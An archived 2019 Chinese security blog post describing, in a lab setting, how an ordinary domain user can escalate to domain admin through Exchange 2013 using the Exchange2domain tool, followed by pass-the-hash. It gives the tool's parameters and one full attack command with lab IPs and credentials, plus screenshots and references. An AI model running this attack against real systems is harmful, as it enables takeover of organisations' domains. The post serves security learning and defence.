---
title: Exchange Privilege Elevation
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Exchange_Privilege_Elevation.html
published_at: '2019-01-23'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Exchange
summary: 此博客主要用来记录自己技术生涯中所学的一些知识,用来分享和备忘。
license: 版权归原作者所有
content_hash: sha256:b88c63bee8c4b18b5015360f2b2e809adfb74f51117907e8d7851f4e1c1c3f07
---

> **原文标题**：Exchange Privilege Elevation
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Exchange_Privilege_Elevation.html>
> **发布日期**：2019-01-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

## 环境

DC : 10.211.55.200
Exchange (2013): 10.211.55.201
Attacker: 10.211.55.2

## 条件

得到某域用户；
与Exchange服务器可互通，不需要入域；

## 利用工具

<https://github.com/Ridter/Exchange2domain>

## 具体过程

获取需要的参数：
`-ah`: 自己的监听服务器ip
 `-u`: 可登录邮箱的用户名
 `-p`:对应该用户的密码
 `-d`: 域名
`-th`:域控ip地址
还有就是Exchange服务器地址，默认使用Exchange的版本号为Exchange2013，其他版本可使用`--exchange-version` 来指定。

Example:

```lsl
python Exchange2domain.py -ah 10.211.55.2 -u sanfeng -p 1qaz@WSX -d cgdomain.com -th 10.211.55.200 10.211.55.201
```

![](./images/02.webp)

获取到hash以后，可通过pash-the-hash来执行命令:

![](./images/03.webp)

## 参考

1. [Privexchange](https://github.com/dirkjanm/privexchange/)
2. [Abusing Exchange: One API call away from Domain Admin](https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin/)
3. [Impacket](https://github.com/SecureAuthCorp/impacket)
